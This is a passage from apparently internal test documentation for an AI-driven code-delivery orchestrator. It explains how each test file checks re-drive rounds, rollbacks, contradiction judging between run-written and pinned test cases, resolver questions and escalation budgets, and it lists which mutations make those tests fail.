(`test_a_leak_is_given_back_in_the_round_and_the_round_is_kept`); a worker
that keeps the copy is rolled back as `evidence_leak` with no set of the
round measured (`test_a_leak_kept_is_rolled_back_with_nothing_measured`).
`_redrive_closure_breach_decided` over real git names a shown base-form
case file the commit changed, as the full closure rule does, and nothing
when no base-form case was shown
(`test_the_closure_of_a_shown_base_form_case_is_decided_at_the_commit`);
every decided field maps to the cause the verdict gives it
(`test_every_decided_field_is_a_rollback_cause`); the re-ask's words carry a
part per kind it holds, a closure entry the run-added rule already names
listed once, `git checkout <start> -- <file>` only for test files and `git
reset --soft <start>` for a leak (`test_the_re_ask_names_each_kind_once`).
On origin/main the two
drive tests fail (the leak is measured whole, then rolled back, with no
re-ask); with the `committed_staged` reader taken out of
`_redrive_commit_breaches_at`, both fail.

An escalated round's gate (`_redrive_escalation_gate`: weakened tests, the
schema scan, the AST script) is of that kind too (#1092): it reads only the
round's diff, yet ran after the round's merge checks, sets, probes, the met
items' read and its test runs. `tests/test_redrive_escalation_gate_at_commit.py`,
over the same `World` with resumable transcripts and the gate's diff reading
stubbed (it voids a commit whose `src/a.ts` says DEFAULTED), records the gate
reads and merge-check gates in one ordered list: a void the re-ask leaves is
given back once (`…-breach1`, each weakened test and schema hit named) and
rolled back as `test_gate_void` with the gate read once and no merge check
or set measured
(`test_a_gate_the_re_ask_cannot_clear_rolls_back_with_nothing_measured`); a
void the re-ask clears keeps the round, each commit's gate read once and
before anything was measured, the verdict taking the drive's read, no set on
the voided commit
(`test_a_gate_the_re_ask_clears_keeps_the_round_measured_once`); an AST
script that could not run asks nothing and measures nothing
(`test_a_gate_that_could_not_run_asks_nothing_and_measures_nothing`); the
re-ask's gate part lists weakened, schema and AST findings and is empty for
a script that could not run
(`test_the_gate_part_names_every_finding_the_worker_can_undo`). On
origin/main all four fail; with the drive's `gates` set to None, the three
drive tests fail.

## "Both can hold" does not keep a run-written case against an item

`tests/test_redrive_run_written_contradiction.py` (DESIGN §8 *"Both can hold"
does not keep a run-written case against an item*, issue #659), over its
`RunWritten` world (the real `_run_delivery_redrive`, real git, a real pytest;
`claude_p` stubbed as implementer, judge and intent resolver).
`test_both_can_hold_by_a_special_case_goes_to_the_resolver`: a `both_can_hold`
on the same entry point and observable (`SPECIAL_CASE`, a joint implementation
keyed on a fixture value) is asked of the resolver, whose question carries the
judge's explanation; on `yes` the run's test is changed in the same round, the
group kept, the item met, no swing scheduled. On origin/main the resolver is
never asked, a keep-both swing is scheduled for the run's own test, and the
rollback note reads "… this existing test … Keep it passing."
`test_a_special_case_the_resolver_rejects_gets_the_keep_both_swing`: on `no`
the swing is scheduled as before, the resolver asked once, and the rollback's
note calls the case the run's own test, with neither "existing test" nor "Keep
it passing". `test_a_reconcilable_run_test_gets_the_keep_both_swing` now uses
`UNRELATED` (every fact false): no question, the swing as before.
`test_a_run_written_both_can_hold_asks_only_on_a_special_case` pins
`_contradiction_asks` / `_contradiction_rule` values (one of the two facts
alone asks nothing; a base case never does; a failed judge never does);
`test_a_task_required_case_is_not_kept_by_the_swing` pins `keep_pinned`;
`test_a_task_required_both_can_hold_keeps_the_rest_judged` pins that judging
continues past a task-required `both_can_hold`; and
`test_a_run_written_break_note_is_never_an_existing_test` pins
`_redrive_break_note`'s wording, both `kept` values. Mutations: the
`both_can_hold` clause of `_contradiction_asks` off fails five tests; the
rollback note site ignoring `run_written` fails the resolver-rejects test.

Issue #665 (the judge's fifth fact, `needs_new_distinction`):
`test_both_can_hold_by_a_new_distinction_goes_to_the_resolver` drives the same
`RunWritten` world with `NEW_DISTINCTION` — every other fact false, as an
unrelated pair, but a joint implementation that needs a new keying option — and
asserts the verdict records the fact, the resolver is asked once with the
judge's explanation, and on `yes` the run's test is changed in the same round
with no swing scheduled. On origin/main the verdict drops the field, the
resolver is never asked, and the group rolls back. Two more rows of
`test_a_run_written_both_can_hold_asks_only_on_a_special_case` pin that the
fact alone asks for a run-written case and never for a base case.
`tests/test_contradiction_judge.py::test_the_prompt_is_the_benched_one` pins
the prompt the fact was benched with (DESIGN §8 *"Both can hold" does not keep
a run-written case against an item* has the counts), and
`tests/test_contradiction_judge_cross_invocation_state.py::test_fact_five_states_its_true_and_false_cases`
pins fact 5's load-bearing clauses inside fact 5 (what makes it true, the three
ways it is false, no mention of the task); that file's fact-4 slice now ends
where fact 5 begins.

## A base case the task keeps outranks a test the run wrote

`tests/test_redrive_base_form_outranks_run_test.py` (DESIGN §8 *A base case
the task keeps outranks a test the run wrote*, issue #750). Its re-drive tests
drive the real `_run_delivery_redrive` on the base-form World
(`tests/test_base_form_redrive.py`'s `_world`) plus a test the run itself
added, `src/companion.test.ts`, whose case fails once `src/a.ts` no longer
says STORED; stubbed are `claude_p` (implementer, intent resolver), the
World's base-form measurement, and the ratchet's failing-test IDs
(`_ratchet_exec` reports the run's case new from staging's content).
`test_the_run_test_changes_and_the_round_that_keeps_the_base_is_kept`: the
round restores the base case and breaks only the run's case; the resolver is
asked once (the question names the run's case, the restored case, the task's
words the judge read and its joint implementation), the implementer changes
the run's case in the same-round follow-up, and the group is kept with the
base case fixed and no opus escalation. On origin/main the same round is
rolled back "restored 1 regression(s) of existing tests and broke 1 case(s),
not strictly fewer". `test_a_resolver_no_hands_the_case_back`: a `no` is a
licence to keep the run's case (#901), so the follow-up is asked
(`kept_cases`); here it changes nothing and the round rolls back on the
counts. `test_an_unsettled_task_verdict_still_asks` (#998): a restored case
whose task verdict is `unsettled` is still a side, so the resolver is asked
(the question carries no judge's "can both hold" or joint implementation for
it), the `yes` changes the run's case in the same round, and the group is
kept; on origin/main nothing was asked and the round rolled back.
`test_a_kept_round_decides_the_run_case_it_leaves_failing` and
`test_a_kept_round_s_no_hands_the_case_back_to_keep` (#998): a round restoring
three base cases and breaking the run's case and one more test (the
same-round route closed, kept 3 > 2) asks the intent question before handing
the run's case on; the pending note is the decided one (`yes`: change it to
agree with the restored cases; `no`: keep what it asserts), never "the
orchestrator judges"; on origin/main nothing was asked.
`test_the_question_shows_judge_evidence_only_for_judged_sides` pins the
question's sentence over a mix of a `both_can_hold` side and a bare one.
`test_a_follow_up_that_leaves_the_run_case_red_rolls_back`: the round rolls
back, the pending note names the existing case the run's case contradicts
(never "Keep it passing"), and the opus attempt, handed that note, changes
the run's case under the cached licence and is kept.
`test_a_follow_up_touching_another_test_file_is_void` pins the stray-file
void. `test_the_latest_answered_task_verdict_decides` and
`test_only_a_break_wholly_of_the_run_s_cases_is_licensed` pin
`_redrive_judged_run_cases`' values: the latest answered verdict per case,
and no licence on another test's failure, a base-form change, committed
held-out material, nothing restored, or a break past
`_REDRIVE_CONTEST_TESTS_MAX`; a restored case with no verdict, or whose latest
verdict is not `both_can_hold`, is a side with no judge's evidence
(`{"case": id}`, #998).
`test_the_run_s_rewrite_of_a_base_case_is_named_as_such` pins the question's
and note's wording for the run's rewrite of a base case (#750's first case).
The closure tests run the real `_base_form_closure_breach` over a real git
repository in #750's file shape (the run reformatted a base import line and
added cases): a follow-up file (`followed`) may write lines of its own
(`_base_form_case_file_kept(own_lines=True)`), while the same file under
another licence (`licensed` only) or with no licence breaches; a follow-up
that changes a base line its start had breaches even when licensed, and one
need not put back a base line already gone at its start (#751).

## A solution defect the latest judgment found outranks a test the run wrote

`tests/test_redrive_solution_defect_outranks_run_test.py` (DESIGN §8 *A
solution defect the latest judgment found outranks a test the run wrote*,
issue #753). Its re-drive tests drive the real `_run_delivery_redrive` on the
base-form World with no base-form case, one residual solution defect in
`src/a.ts` (`conformance._final.residual_defects`) and a test the run itself
added, `src/parse.test.ts`, whose case fails once `src/a.ts` carries the
defect's fix while the test still asserts the OLD value; stubbed are
`claude_p` (implementer, intent resolver) and the ratchet's failing-test IDs.
`test_the_run_test_changes_and_the_defect_fix_is_kept`: the group handed the
defect fixes it and breaks only the run's case; the resolver is asked once
(`intent-run-case-…`, the question naming the run's case and the defect's
where, concrete case and why), the implementer changes the run's case in the
same-round follow-up, and the group is kept with `run_test_change.defects`
the defect's key and the defect driven. On origin/main the round is rolled
back "1 test(s) newly fail". `test_a_resolver_no_hands_the_case_back_and_names_the_run_s_test`:
a `no` hands the case back to keep (#901); a follow-up that changes nothing
rolls back, and the pending note calls the case the run's own test, never
"Keep it passing" (on main it called it an existing test).
`test_a_follow_up_that_leaves_the_run_case_red_rolls_back` pins the rollback
note naming the defect's key. `test_the_judged_sides_conditions` and
`test_the_question_and_note_carry_both_kinds_of_side` pin
`_redrive_judged_run_cases`' values (a handed defect is a side alone; #750's
other conditions unchanged) and the wording with both kinds of side.
Mutation: with the group's defect sides emptied, the three re-drive tests
fail.

## A run-written case the sides keep is handed back, not a veto

`tests/test_redrive_run_case_the_sides_keep.py` (DESIGN §8 *A run-written
case the sides keep is handed back, not a veto*, issue #901). Its re-drive
tests drive the real `_run_delivery_redrive` on the #753 and #750 Worlds
above with the resolver answering `no`; besides those Worlds' stubs, the
kept-case measurement (`_redrive_kept_run_cases`) is stubbed there, since
their TypeScript trees have no runner.
`test_a_no_hands_the_case_back_and_the_defect_fix_is_kept`: the defect's fix
breaks the run's case, the follow-up note tells the same worker to keep what
it asserts (code or form only, never delete, skip or loosen), its form change
is measured, and the group is kept with the fix (`kept_cases`, the defect
driven); on main the round rolled back "1 test(s) newly fail".
`test_a_follow_up_that_drops_the_kept_case_is_void`: the ratchet sees no
failure once the case is gone, the kept-case measurement does, and the round
rolls back on the void. `test_a_follow_up_that_leaves_the_kept_case_red_rolls_back`
pins the keep wording of the next note.
`test_a_no_against_a_restored_base_case_is_handed_back_too` is #750's side.
`test_an_open_answer_licenses_nothing` pins that a question still open
licenses neither kind. `test_the_note_splits_cases_to_change_from_cases_to_keep`
pins a mixed licence's note. `test_kept_cases_are_those_reported_passed`
runs the real `_redrive_kept_run_cases` on a real confined pytest run (a
passing case kept; a failing one and one the file no longer has not), and
`test_an_unmeasured_kept_case_records_why` its typed no-verdict reason.
Mutation: with `if d != "yes": return {}` restored in
`_redrive_judged_run_licence`, six fail (the five re-drive tests and
`test_an_open_answer_licenses_nothing`); with the kept-case check disabled,
four fail; with the open-answer guard dropped,
`test_an_open_answer_licenses_nothing` fails.

## Run-written is decided per case, not per file

`tests/test_redrive_base_case_in_run_written_file.py` (DESIGN §8 *Run-written
is decided per case, not per file*, issue #1004). Two selection tests drive
the real `_redrive_pinned_breaks` on a real git repository. In
`test_a_base_case_beside_cases_the_run_appended_is_a_base_case`, the base's
test file holds one case and the run appends a block before the group. The
base's case comes back as a base row `{id, file}`, and only the appended case
comes back as `form: run` at the group's start. In
`test_a_base_case_the_run_changed_is_the_run_s`, the run changed the base
case's own lines, so it stays `form: run`.
`test_a_defect_fix_breaking_a_base_case_is_never_licensed_as_the_run_s`
drives the real `_run_delivery_redrive` on the #753 World above, with
`src/parse.test.ts` put on the base (it wraps `tests/test_delivery_redrive.py`'s
`_repo`) and the run appending a block to it. The defect's fix breaks the
base's case. The intent resolver is never asked, no `intent-run-case-…`
question is recorded, there is no `run_test_change`, and the round is rolled
back on the base's case with the base's case untouched. The pending note
calls it an existing test to keep passing, never "this run itself wrote
earlier". On origin/main the resolver
was asked about it as the run's own test. Mutation: with the per-case branch
disabled, so every new failure in a file the run changed is `form: run`
again, two of the three tests fail. The test where the run changed the case
passes either way.

## A trade against the run's own test is judged, and a conflict stops only its pair

`tests/test_redrive_trade_scope.py` (DESIGN §8 *Delivery re-drive* rules 5 and
6, *A held-out set case the run's test contradicts is judged the same way*,
issue #684). Every test drives the real `_run_delivery_redrive`.
`test_a_conflict_on_the_shown_sets_still_runs_the_held_back_round`
(`tests/test_delivery_redrive.py`'s `World`, four sets, two held back, the set
evaluation stubbed): two attempts each fix both shown defect files by breaking
their controls, so the recurring pairs are one conflict (round 2, four pairs),
and a third drive is the held-back round — `held_defect` notes only, naming the
held-back cases, kept, both held-back files fixed — with the outcome
`unconverged` on the conflict's reason. On origin/main the conflict ended the
re-drive after two drives. `test_a_legacy_single_conflict_is_still_an_outcome_reason`
pins `_redrive_conflicts` / `_redrive_conflicted` over a state carrying the
old single `conflict` beside the list. The other three use
`tests/test_redrive_run_written_contradiction.py`'s `RunWritten` world (real
git, a real pytest; the item met, the shown set's case asserting the opposite
of the run's own test; `claude_p` stubbed as implementer, judge and intent
resolver): `test_a_set_case_the_task_requires_changes_the_run_test_in_the_same_round`
— the run's case is judged against the set case (the set file in the payload's
`independent/`, the verdict's `set_case`, `item_index` null), the resolver is
asked about "the behaviour that held-out case asserts", the same-round
follow-up names the held-out set's case, and the round is kept with no trade
pair and every test green; `test_a_set_case_the_task_does_not_require_leaves_the_trade_rule`
— on `no` the group rolls back as a trade, the note calls the case the run's
own test (neither "existing test" nor "Keep it passing"), the verdict is
reused, and the recurring pair is a conflict;
`test_a_settled_case_left_red_is_never_half_of_a_trade` — the set case wins
but each follow-up changes nothing: both rounds roll back, no trade pair and no
conflict is recorded, and the note says to change the run's test to what that
case asserts. On origin/main the two set-case tests before it fail (with the
held-back and legacy tests): no judge is asked, the note reads "this existing
test … Keep it passing", and the second attempt is a conflict that stops the
re-drive. Mutations: the per-pair filter off
(`F_open = F`) fails the held-back test; no set sides (`set_sides = []`) fails
the three set-case tests; the settled pairs kept in `trade_pairs` fails the
settled-case test. `tests/test_delivery_redrive.py`'s recurring-trade test
reads `conflicts[0]`.

## A probe the task does not ask for is withdrawn

`tests/test_redrive_withdrawn_probe.py` (DESIGN §8 *A probe the task does not
ask for is withdrawn*, §11 source (c), issue #682), over `RunWritten`
(`tests/test_redrive_run_written_contradiction.py`: the real
`_run_delivery_redrive`, real git, a real pytest; `claude_p` stubbed as
implementer, judge and intent resolver) with the item re-judge's workers
stubbed too (`_delivery_judge_unmet`, `_falsify_items`, as
`tests/test_redrive_recheck_vote.py` does).
`test_an_exclusive_probe_the_task_does_not_ask_for_is_withdrawn`: an
`exclusive` verdict and a resolver `no` with `task_asks` `none` — the group
rolls back, `probe_withdrawn == [0]`, nothing contested, no swing, no
`rollback_pass`, `withdrawn_probes` names the verdict's question, the judge
re-reads item 0 and a fresh falsifier runs, the item leaves `unmet_final`,
and the outcome's only reason is the world's own missing failing-test-ID diff
(on origin/main the probe is contested and the run ends `unconverged` on it).
`test_a_withdrawn_probe_leaves_the_judges_unmet_standing`: the judge still
finds it unmet — unmet by `judge` alone, the sample `confirmed: False` with
`withdrawn`, and the next swing is not handed the withdrawn probe.
`test_a_special_case_for_a_probe_the_task_does_not_ask_for_gets_no_swing`: a
`both_can_hold` (`SPECIAL_CASE`) withdrawn the same way schedules no swing.
`test_a_no_that_requires_both_keeps_the_keep_both_swing`, the converse:
`task_asks` `all` withdraws nothing and the swing and contest stand (passes on
origin/main by design). `test_only_a_resolver_no_on_none_withdraws` pins
`_contradiction_probe_not_required` (`part`/`all`, a user's `no` over a
resolver `none`, and a base case withdraw nothing);
`test_the_run_written_question_names_the_probe_as_its_statement` the
question's last sentence; `test_a_later_recheck_reads_a_withdrawn_item_without_its_probe`
`_redrive_recheck_items`' routing (judged, the probe never re-run); and
`test_a_pass_reads_a_withdrawn_item_an_interruption_left_unread` the
pass-start re-judge. The existing `_intent("no")` tests of the run-written
file state no `task_asks`, so they keep the conflict rule unchanged. On
origin/main 10 of the first 11 tests fail (the converse passes); with
`_redrive_withdraw_probes` returning nothing, the three withdrawal re-drive
tests fail; with the pass-start re-judge placed after the pass's early exit,
the interruption test fails.

## A keep-both round the required items rolled back is evidence about the case

`tests/test_task_contradiction_rollback_evidence.py` (DESIGN §8 *A keep-both
round the required items rolled back is evidence about the case*, issue
#839): the real `_check_existing_behaviour` (real git, a real confined pytest,
B*), `_redrive_base_form_notes`, `_redrive_base_form_attempt`,
`_redrive_base_form_settled` and `_pr_tracked_test_lines`, with only
`claude_p` stubbed. A broken case judged
`both_can_hold`, then a re-drive attempt that held it and was rolled back on
a required item its ratchet judge confirmed unmet with a cited part: the
attempt records `held` and `unmet`; the check of the tree that ships asks the
judge again (two calls, not one), its input carrying the rounds, the unmet
part and the cite, and its system prompt the benched prompt plus
`_task_contradiction_evidence.md`; an `exclusive` naming that item moves the
case to `task_required` with `item_index` 2 and `evidence_rounds` `["r1g0"]`,
and the PR line names the round and the item. A rollback on a merge check is
no evidence: the cached verdict is reused, no call, the benched prompt alone.
An `item_index` the evidence does not name leaves the term check, which a
constraint sentence fails (`no term ('')`). `_redrive_rollback_unmet` keeps
only judge-confirmed regressed items whose `unmet` parts carry a citation.
Three of the four tests fail on origin/main (the no-evidence one is a guard
that holds there too).

Mutations: the evidence left out of the verdict's key fails two; the
`item_index` tie disabled in `_task_contradiction_check` fails the
end-to-end test.

## A defect's fix that breaks a pinned case is one question

`tests/test_defect_case_one_adjudication.py` (DESIGN §8 *Delivery re-drive*
rule 8 *A defect's fix that breaks a pinned case is one question*, issue
#1001), 6 tests, all failing on origin/main. Only `claude_p` is stubbed.
The real `_task_required_broken_cases` / `_task_contradiction_verdict` (real
git, the broken-case row given rather than measured: B* is not this rule):
a case judged `both_can_hold` without a defect side is judged again when the
group was handed a solution defect, its prompt carrying the defect's where,
item and the resolver's answer and its system prompt
`_task_contradiction_defects.md`, under a new key, and an `exclusive` tied
through the defect's item moves it to `task_required` with `item_index` and
`evidence_defects`; without a defect the cached verdict is reused.
`_redrive_defect_case_record`: the pair recorded by the case with its
verdict, once per `(round, group)`, and the second rollback under a new
defect key declares one conflict naming both. Two real
`_run_final_conformance` → `_run_delivery_redrive` runs over a seeded pair:
one rollback hands the defect on with `pinned_cases` on opus/high; a declared
conflict hands it to no group and names the conflict. The set-aside's
task-form question carries the case and verdict and gets a new id, its code
form none. One real re-drive whose defect fix breaks a pinned case twice
(`_base_form_regressions` stubbed, `_task_required_broken_cases` wrapped):
rolled back twice, the defect handed to the ratchet's judge each time, the
second drive escalated with the case, then one conflict and no third
drive. Mutations — the defects dropped from the key, the conflict drop, the
bound, the question id, the escalation, the group-start pairing, the
rollback record, the base-form check's `defects` — each fail at least one
test.

## Every broken pinned case is judged against the task before anything restores it

`tests/test_task_contradiction_judge.py` (DESIGN §8 *Every broken pinned case
is judged against the task before anything restores it*, issue #478): the
real `_check_existing_behaviour` (real git, a real confined pytest through the
suite's sandbox emulator, B*), `_redrive_base_form_notes`, `_decide_outcome`,
`_ratchet_exec(base_form=True)`, `_delivery_ratchet` and
`_pr_tracked_test_lines`, with only `claude_p` stubbed as the
`task_contradiction_judge`. A wave that retried a 500 and rewrote "does not
retry a 500" has the case judged once, its prompt holding the base form's
failing line (`assert should_retry(500) is False`, line 4) and never the
run's rewrite; `exclusive` moves it to `task_required`, offers no note, and
leaves no `existing_behaviour_changed` reason; a second check on a moved tree
makes no second call. A `both_can_hold`, a `same_behaviour` false, a quote
not verbatim, a quote longer than a sentence, and terms too short, absent
from the failing line and name, only in the path the case id repeats
(`client` in `tests.test_client.test_does_not_retry_a_500`) or not a whole
word each
leave the case a regression with its note and its outcome reason; so do a
failed worker (no operator question; asked again next check), a parser case
the task never mentions (an adversarial `retry` answer rejected), a vague
task, and a case with no failing line (no call). A round breaking the case
is judged before the ratchet: `exclusive` keeps it out of
`base_form_changed` and the rollback reason, `both_can_hold` rolls it back.
A case whose name says nothing of retrying and whose failing line names the
behaviour only in a camelCase identifier (`assert shouldRetry(500) is
False`) is tied by `retry` all the same and moved
(`test_a_term_ties_through_a_camel_case_identifier_of_the_failing_line`):
`_bounded_occurs` reads an identifier's words at a lower-case letter or
digit before a capital and at a capital ending a run of capitals, not only
at non-alphanumerics. Value cases pin
`shouldRetry`, `ShouldRetry`, `durationSeconds`, `HTTPRetryPolicy` and
`http2Client` as tying and `shouldRetrying`, `parseURLs`, `try` in
`shouldRetry` as not.
A file named after the behaviour it pins takes no tie away (#1113): the
pinned file `tests/test_retry.py`, whose failing line (`assert decide(500)
is False`) names no retry and whose case does, is moved to `task_required`
with no note and no outcome reason
(`test_a_case_in_a_file_named_after_its_behaviour_is_excused`, failing on
the code before #1113 with "names the test file"); value cases tie `retry`
in `httpRetryPolicy.test.ts`, `retry-policy.test.ts` (a jest title) and
`tests/test_retry.py`. `_case_own_name` drops only the leading segments an
id repeats from its path, compared by words: pytest's
`tests.test_client.` and a `TestClient` class, Java's
`com.example.HttpClientTest.`, minitest's `ClientTest#`, `tests::client::`;
it keeps the last segment (`tests.test_retry.test_retry`), a class not named
after the file, and every title. A word an id has only from its path ties
nothing for the pytest, Java and minitest forms. Mutations: the path clause
put back fails 5 tests; `_case_own_name` returning the whole id fails 11,
including the vague-task test.
The prompt is pinned by sha256 (`test_the_prompt_is_the_benched_one`).

## A pinned case a required item's probe contradicts is task-required

`tests/test_contradiction_judge.py` (DESIGN §8 *Delivery re-drive* rule 4):
the real `_run_delivery_redrive` over `tests/test_shown_probe_contest.py`'s
World (real git, a real confined pytest, the probe re-run in its sandbox, B*,
the base-form check), with the probe asserting the opposite of the pinned case
for the same input. `claude_p` plays the implementer and answers the
`contradiction_judge` with recorded verdicts; the facts script's read of a
pytest file is stubbed (`_facts_for`), as every pytest-probe gate test stubs
it. An `exclusive` verdict keeps the group with its test update, contests
nothing, makes the item met, and on the tree that ships moves the case to
`existing_behaviour.task_required`, out of the outcome's reasons and into the
PR's "existing test changed because required item 0 contradicts it" line; a
`both_can_hold` verdict, an `exclusive` without its three facts, a quote not
verbatim and a quote that is no assertion of the case each keep today's
rollback and contest; the judge's payload holds the base's pinned file and
never the group's rewrite, and is gone after the call; a settled case the
commit left failing is still a new failure, the next group is told the item
contradicts it, and the verdict is reused without a second call. Where node
and typescript are present, the code the two tests reach and the real facts
script's assertion spans verify a TS verdict (a quoted `expect` passes, a
quoted setup line of the case does not). The prompt is pinned by sha256
(`test_the_prompt_is_the_benched_one`), and
`tests/test_contradiction_judge_cross_invocation_state.py` pins the 2026-11-23
cross-invocation-state carve-out *inside* the `mutually_exclusive` fact (a
substance check on fact 4's load-bearing clauses and its task-blindness),
re-benched on representative cases (0 false `exclusive` of 24; the
cross-invocation-state shape `exclusive` 6/6).
`tests/test_keep_both_every_broken_case.py` drives the real
`_redrive_task_required` and `_redrive_keep_both_schedule` with the judge
stubbed: when a probe breaks two pinned cases and the first is
`both_can_hold`, the second is judged and the keep-both swing is scheduled;
a second case `exclusive`/`unsettled` gets no swing; a first case that is
neither stops the judging (no added judge calls); the task-required route
stays all-or-nothing. The first two fail on the pre-fix code (barnacle
#795 round 5: second case never judged, swing unreachable).
`tests/test_contradiction_verdict_shared_probe.py` drives the real
`_run_delivery_redrive` over `tests/test_contradiction_judge.py`'s `Judged`
world with three required items unmet on one saved probe (DESIGN §8
*Delivery re-drive* rule 4, #1097): the group makes the probe pass and breaks
the pinned case, the judge is called once and its `both_can_hold` answer is
recorded for each item (`reused_from` naming item 0's), every item gets its
keep-both swing on opus/high and none is contested; an `unsettled` answer
reused for item 1 asks item 1's own intent question (`-i1`, its words). Both
fail on the pre-fix code (one record, item 0's: items 1 and 2 contested).
Copying the intent fields across items fails neither: `_contradiction_intent`
rewrites them from the record's `item_index`.
`tests/test_redrive_unjudged_break_not_contested.py` drives the real
`_run_delivery_redrive` over `tests/test_shown_probe_contest.py`'s world with
a base test pinning `_REDRIVE_CONTEST_TESTS_MAX + 1` cases the honest fix
breaks (DESIGN §8 *A break too wide to judge contests nothing*, #602): the
round is rolled back with `pinned_unjudged`, nothing contested, no judge
called; the next round is driven with every broken case and the rolled-back
commit in its prompt, its fix that keeps both is kept, and the outcome is
`done`. A break of exactly the bound still contests. The first fails on the
pre-fix code (one implementer call, the probe contested).
`tests/test_escalation_own_budget.py` drives the real
`_run_delivery_redrive` with `subtask_redrive_rounds = 1`, so the round that
schedules an escalation is its owners' last (DESIGN §8 *Delivery re-drive*
rule 8's second exception): the keep-both swing still runs on opus/high and
keeps both; a spent swing is not admitted again (the probe contests, one
`escalation_swing` group in all); the base-form opus attempt runs and is
kept; with the re-drive's wall time spent the swing is not driven; and
`_redrive_escalation_open` reads the `escalation` mark. The first three and
the unit test fail on the pre-fix code (barnacle batch 2 #795: the swing
scheduled in round 1 was skipped for `budget`). The existing keep-both and
base-form tests run with rounds to spare, which is why they never saw it.
`tests/test_keep_both_redrive.py::test_a_sibling_group_never_contests_an_item_before_its_swing`
drives the real `_run_delivery_redrive` with two subtasks claiming item 0 in
different files, so each round has two groups (DESIGN §8 *A keep-both swing
before a reconcilable probe is contested*, #683): round 1's group 0 schedules
the swing and group 1 is not handed the item (`nothing_left`, nothing
contested); round 2's swing runs on opus/high and keeps both, and the group
after it is not handed the item either. With
`test_an_item_is_not_open_while_its_swing_is_pending_or_driving` (the
`unswung` open rule) it fails on the pre-fix code (group 1 contested the item
before its swing ran); with the rule made always-open both fail, and with only
the this-round half (`round_kb`) dropped both fail (round 2's group 1
contested the item the swing had just met). Each escalation also leaves the owner's counter at the
rounds before it (it draws none), and the #748 shape — one owner holding a
base-form note and an unmet item, two rounds — drives the item in round 3
after the opus attempt alone in round 2, instead of skipping it for `budget`;
that test and both counter assertions fail on 0.96.0, which admitted an
escalation past a spent counter but still drew a round when one was left.
`tests/test_passing_rollback_not_spent.py` drives the real
`_run_delivery_redrive` (the shown-probe World with the run's own subtask
having added the pinning test, so breaking it is a new failure and not a
pinned conflict) with one round per owner (DESIGN §8 rule 8, *A fix that
passed is not a fix that did not pass*): a group that made the probe pass
and was rolled back is driven again, its note carrying the rolled-back
round's whole change (`git diff <pre_sha> <commit>`) and the reason, and the
second drive is kept; a round that commits its fix and then a commit holding
only the harm hands on a `read_it` range that shows the fix, where the
round's last commit alone does not (#800; it fails on the code that recorded
only that last commit, as does `_redrive_note`'s unit test of the range and
of a legacy entry with no `pre_sha`, read as `git show`); a second
probe-passing rollback spends the key (two drives, the item unmet); a
rollback whose probe still failed spends it as before; a pinned conflict
keeps its contest path; `_redrive_passing_rollback` reads typed fields
only. The first two and the unit test fail on the pre-fix code (both
barnacle batches: 10 probe-passing rollbacks of 12 items, 11 of them ended unmet).
`tests/test_keep_both_redrive.py::test_a_swing_past_the_cap_is_told_its_round_and_no_budget`
drives the real `_run_delivery_redrive` with `subtask_redrive_rounds = 1`,
so round 2 is the keep-both escalation swing, run past the cap with the
owner's counter still at 1 (DESIGN §8 *Delivery re-drive* rule 8, *The note
names its round and states no budget*, #981): the two implementer notes open
exactly `DELIVERY RE-DRIVE (round 1).` and `DELIVERY RE-DRIVE (round 2).`.
It fails on the pre-fix code, which paired the run's round ordinal with the
per-subtask cap and told the swing's worker `round 2 of 1`.
`tests/test_redrive_swing_kill_bound.py` drives the real
`_run_delivery_redrive` and its resume path (`_resolve_in_flight_redrive`,
the real rollback on a real staging tree) with the item's owner's re-drive
rounds spent, so its one chance is rule 8's swing (DESIGN §8 *Delivery
re-drive* rule 8, a key charged when its group is driven): the implementer
killed (a `BaseException`) on every attempt across five resumes reloaded from
disk runs exactly two sessions, one refund recorded (`0:judge@1`), and the
last pass's group is `skipped: budget`; one kill then a verdict drives the
item twice and a third process drives nothing; a swing that reaches its
verdict records no refund; the key and its charge are on disk before the
session starts; and the two helpers (`_redrive_charge_handed`,
`_redrive_refund_handed`) refund once per draw and never un-hand a key
handed before the charge. All six fail on the pre-fix code, where the kill
loop runs five sessions, one per resume (#544).
`tests/test_redrive_item_fresh_probe_continuation.py` drives the real
`_run_delivery_redrive` over the shown-probe World, with the re-check's fresh
falsifier (`_falsify_items`) confirming a second probe of the item once round
1's one-input fix made the first pass and was kept (DESIGN §8 rule 8, *A fresh
probe of an item already driven is a continuation, not a first attempt*;
#848): with one round per owner the later probe gets no swing (round 2
`skipped: budget`, one implementer call, the item `unrouted_item` `budget`);
with two, round 2's note carries round 1's `previous_attempts` (its `git diff`
range) and the first probe as `earlier_probes`, with the `UNMET AGAIN:`
paragraph. Unit tests pin `_redrive_never_handed`'s item reading (item 1 is no
prefix of item 10), `_redrive_item_earlier_probes` (a held-back probe and the
note's own are not listed) and `_redrive_item_attempts` (rolled-back and
failing groups are not attempts) and `_redrive_item_history` (a note still on
a probe a kept fix made pass gets no attempts; a fresh probe or the judge
does). All six fail on 0.113.154; with only the
item reading undone, the swing test, the unit test and
`test_every_confirmed_finding_routed_or_typed.py`'s later-probe case fail; with
only the note fields undone, the note test fails. `tests/test_redrive_withdrawn_probe.py`
pins that a withdrawn probe's key leaves `evidence_handed` (it fails with that
un-handing undone).
`tests/test_redrive_ceiling_counts_verdicts.py` drives the real
`_run_delivery_redrive` and its resume path the same way, with one owner
(`max_rounds` 3) and two rounds (DESIGN §13 *A round handed back spends no
budget of any kind*): a kill, then a verdict and a kill, leave three rounds
on record, one of them spent (`_redrive_rounds_spent` 1, the owner at 1 of
2), and the next process drives the owner's second round, never stopping
on the round ceiling; a draw cut off twice is marked `interrupted:
{refunded: true}` then `{refunded: false}` and counts once, as the owner's
counter does; a base-form opus attempt driven past its owner's one round
(an escalation, drawing none) leaves the count at the owner's 1; and
`_redrive_rounds_spent` counts rounds, not groups, and no round that drew
nothing. The first fails with the ceiling back on `len(rounds)` (the
re-drive stops after round 3 with a round left, #704's shape); the first
two fail with the mark removed; the last two fail with a round counted by
its driven groups (`pre_sha`) instead of its draws.
`tests/test_redrive_pause_continues_group.py` (3 tests, #884) pins DESIGN
§6 *A delivery re-drive group leerie's own account pause cut off is
continued, never redone* on the real `_run_delivery_redrive` and
`_resolve_in_flight_redrive` over the `World`, the pause the real
`RateLimitedExit` raised inside the worker and marked as `main()` marks it:
a group paused after its commit is continued by one implementer whose
staging is that commit, with the group's prompt and note and
`_redrive_pause_note`, its commit kept under the fix, its count drawn once
and its ledger attempt ending `kept`; a continuation paused again (login,
then a rate limit) is continued again on the newer commit; and a paused
group whose staging no longer descends from its start is rolled back, its
ledger attempt ending `interrupted` on the commit it stopped on. All three
fail on the code before #884; with the continuation disabled the first two
